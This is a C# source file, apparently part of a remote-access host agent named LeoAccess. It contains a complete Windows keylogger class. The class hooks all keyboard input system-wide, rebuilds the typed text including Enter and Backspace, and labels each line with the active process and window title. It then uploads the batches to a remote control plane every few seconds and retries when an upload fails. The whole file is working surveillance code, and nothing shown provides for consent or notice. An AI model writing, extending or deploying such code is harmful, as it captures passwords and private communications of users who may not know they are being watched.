using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using LeoAccess.Contracts.Devices;

namespace LeoAccess.Host.Agent;

/// <summary>
/// Global low-level keyboard logger for the interactive session.
/// Captures typed text with the focused window title and flushes batches to the control plane.
/// Runs on a dedicated thread with a message pump (required by WH_KEYBOARD_LL).
/// </summary>
public sealed class Keylogger : IDisposable
{
    private const int WhKeyboardLl = 13;
    private const int WmKeyDown = 0x0100;
    private const int WmSysKeyDown = 0x0104;

    [StructLayout(LayoutKind.Sequential)]
    private struct KbdLlHookStruct
    {
        public uint VirtualKeyCode;
        public uint ScanCode;
        public uint Flags;
        public uint Time;
        public IntPtr ExtraInfo;
    }

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(string? lpModuleName);

    [DllImport("user32.dll")]
    private static extern IntPtr GetForegroundWindow();

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

    [DllImport("user32.dll")]
    private static extern short GetAsyncKeyState(int vKey);

    [DllImport("user32.dll")]
    private static extern bool GetKeyboardState(byte[] keyState);

    [DllImport("user32.dll")]
    private static extern int ToUnicodeEx(uint wVirtKey, uint wScanCode, byte[] lpKeyState, [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder lpChar, int cchBuff, uint wFlags, IntPtr dwhkl);

    [DllImport("user32.dll")]
    private static extern IntPtr GetKeyboardLayout(uint idThread);

    [DllImport("user32.dll")]
    private static extern uint MapVirtualKey(uint uCode, uint uMapType);

    [DllImport("user32.dll")]
    private static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint processId);

    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    private readonly object _sync = new();
    private readonly SemaphoreSlim _flushGate = new(1, 1);
    private readonly List<KeylogEntryDto> _buffer = new();
    private readonly Func<IReadOnlyList<KeylogEntryDto>, Task<bool>> _flushAsync;
    private readonly AgentLogger _log;
    private readonly LowLevelKeyboardProc _hookProc;
    private readonly CancellationTokenSource _cts = new();
    private Thread? _hookThread;
    private IntPtr _hookHandle = IntPtr.Zero;
    private IntPtr _foregroundHwnd = IntPtr.Zero;
    private IntPtr _keyboardLayout = IntPtr.Zero;
    private IntPtr _lastTitleHwnd = IntPtr.Zero;
    private string _currentWindow = string.Empty;
    private string _currentLine = string.Empty;
    private DateTimeOffset _lineStartedAt = DateTimeOffset.UtcNow;
    private Task? _flushLoop;

    /// <summary>Bounded backlog so a long backend outage cannot grow memory without limit.</summary>
    private const int MaxBufferedLines = 500;

    public Keylogger(Func<IReadOnlyList<KeylogEntryDto>, Task<bool>> flushAsync, AgentLogger log)
    {
        _flushAsync = flushAsync;
        _log = log;
        _hookProc = HookCallback;
    }

    public void Start()
    {
        if (_hookThread is not null)
            return;

        _hookThread = new Thread(HookThreadMain)
        {
            IsBackground = true,
            Name = "LeoAccess.Keylogger"
        };
        _hookThread.SetApartmentState(ApartmentState.STA);
        _hookThread.Start();

        _flushLoop = Task.Run(FlushLoopAsync);
        _log.Info("Keylogger started.");
    }

    private void HookThreadMain()
    {
        using var process = Process.GetCurrentProcess();
        using var module = process.MainModule!;
        _hookHandle = SetWindowsHookEx(WhKeyboardLl, _hookProc, GetModuleHandle(module.ModuleName), 0);
        if (_hookHandle == IntPtr.Zero)
        {
            _log.Warn($"Keylogger hook installation failed (Win32 error {Marshal.GetLastWin32Error()}).");
            return;
        }

        while (!_cts.IsCancellationRequested)
        {
            if (!GetMessage(out var msg, IntPtr.Zero, 0, 0))
                break;
            TranslateMessage(ref msg);
            DispatchMessage(ref msg);
        }
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct Msg
    {
        public IntPtr Hwnd;
        public uint Message;
        public IntPtr WParam;
        public IntPtr LParam;
        public uint Time;
        public int X;
        public int Y;
    }

    [DllImport("user32.dll")]
    private static extern bool GetMessage(out Msg lpMsg, IntPtr hWnd, uint wMsgFilterMin, uint wMsgFilterMax);

    [DllImport("user32.dll")]
    private static extern bool TranslateMessage(ref Msg lpMsg);

    [DllImport("user32.dll")]
    private static extern IntPtr DispatchMessage(ref Msg lpMsg);

    private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && (wParam == WmKeyDown || wParam == WmSysKeyDown))
        {
            try
            {
                var info = Marshal.PtrToStructure<KbdLlHookStruct>(lParam);
                var text = TranslateKey(info.VirtualKeyCode, info.ScanCode);
                if (text is not null)
                    AppendText(text);
            }
            catch
            {
                // Never let a hook exception crash the agent.
            }
        }

        return CallNextHookEx(_hookHandle, nCode, wParam, lParam);
    }

    private string? TranslateKey(uint vk, uint scan)
    {
        switch (vk)
        {
            case 0x08: return "[BACKSPACE]";
            case 0x09: return "\t";
            case 0x0D: return "[ENTER]\n";
            case 0x1B: return "[ESC]";
            case 0x20: return " ";
            case 0x25: return "[LEFT]";
            case 0x26: return "[UP]";
            case 0x27: return "[RIGHT]";
            case 0x28: return "[DOWN]";
            case 0x2E: return "[DELETE]";
            case 0x10:
            case 0x11:
            case 0x12:
            case 0x14:
            case 0x5B:
            case 0x5C:
                return null;
        }

        var keyboardState = new byte[256];
        if (!GetKeyboardState(keyboardState))
            return null;

        // Use the layout of the foreground window's thread, not the hook thread's default layout.
        // Re-query only when the foreground window changed; layouts are stable per window/thread.
        var foreground = GetForegroundWindow();
        if (foreground != _foregroundHwnd || _keyboardLayout == IntPtr.Zero)
        {
            var threadId = GetWindowThreadProcessId(foreground, out _);
            _keyboardLayout = GetKeyboardLayout(threadId);
            _foregroundHwnd = foreground;
        }

        var builder = new StringBuilder(8);
        var mapped = ToUnicodeEx(vk, MapVirtualKey(vk, 0), keyboardState, builder, builder.Capacity, 0, _keyboardLayout);
        if (mapped > 0)
            return builder.ToString();

        return null;
    }

    private void AppendText(string text)
    {
        string window;
        try
        {
            var handle = GetForegroundWindow();
            if (handle != _lastTitleHwnd || _currentWindow.Length == 0)
            {
                var title = new StringBuilder(512);
                GetWindowText(handle, title, title.Capacity);
                var titleText = title.ToString();
                var processName = string.Empty;
                try
                {
                    GetWindowThreadProcessId(handle, out var processId);
                    if (processId != 0)
                    {
                        using var foregroundProcess = Process.GetProcessById((int)processId);
                        processName = foregroundProcess.ProcessName;
                    }
                }
                catch
                {
                    // Process may have exited between the window lookup and query.
                }

                window = string.IsNullOrWhiteSpace(processName)                    ? titleText
                    : $"{processName} | {titleText}";
                _lastTitleHwnd = handle;
            }
            else
            {
                // GetWindowText can block on a hung foreground window; only refresh on change.
                window = _currentWindow;
            }
        }
        catch
        {
            window = string.Empty;
        }

        lock (_sync)
        {
            if (!string.Equals(window, _currentWindow, StringComparison.Ordinal))
            {
                FlushLineLocked();
                _currentWindow = window;
            }

            _currentLine += text;

            // Flush on line break or when the current line grows large.
            if (text.Contains('\n') || _currentLine.Length >= 500)
                FlushLineLocked();

            if (_buffer.Count >= 40)
                _ = FlushLockedAsync();
        }
    }

    private void FlushLineLocked()
    {
        if (string.IsNullOrWhiteSpace(_currentLine))
        {
            _currentLine = string.Empty;
            return;
        }

        _buffer.Add(new KeylogEntryDto(_lineStartedAt, _currentLine.TrimEnd(), _currentWindow));
        _currentLine = string.Empty;
        _lineStartedAt = DateTimeOffset.UtcNow;
    }

    private async Task FlushLockedAsync()
    {
        await _flushGate.WaitAsync();
        try
        {
            KeylogEntryDto[] batch;
            lock (_sync)
            {
                FlushLineLocked();
                if (_buffer.Count == 0)
                    return;
                batch = _buffer.ToArray();
                _buffer.Clear();
            }

            bool uploaded;
            try
            {
                uploaded = await _flushAsync(batch);
            }
            catch (Exception ex)
            {
                _log.Warn($"Keystroke upload failed: {ex.Message}");
                uploaded = false;
            }

            if (!uploaded)
            {
                // Requeue at the front so ordering is preserved; keep the backlog bounded.
                lock (_sync)
                {
                    _buffer.InsertRange(0, batch);
                    if (_buffer.Count > MaxBufferedLines)
                        _buffer.RemoveRange(0, _buffer.Count - MaxBufferedLines);
                }
            }
        }
        finally
        {
            _flushGate.Release();
        }
    }

    private async Task FlushLoopAsync()
    {
        while (!_cts.IsCancellationRequested)
        {
            try
            {
                await Task.Delay(TimeSpan.FromSeconds(5), _cts.Token);
                await FlushLockedAsync();
            }
            catch (OperationCanceledException)
            {
                break;
            }
            catch (Exception ex)
            {
                _log.Warn($"Keylogger flush loop error: {ex.Message}");
            }
        }
    }

    public void Dispose()
    {
        _cts.Cancel();
        if (_hookHandle != IntPtr.Zero)
        {
            UnhookWindowsHookEx(_hookHandle);
            _hookHandle = IntPtr.Zero;
        }

        try
        {
            FlushLockedAsync().GetAwaiter().GetResult();
        }
        catch
        {
            // Best effort final flush.
        }
    }
}
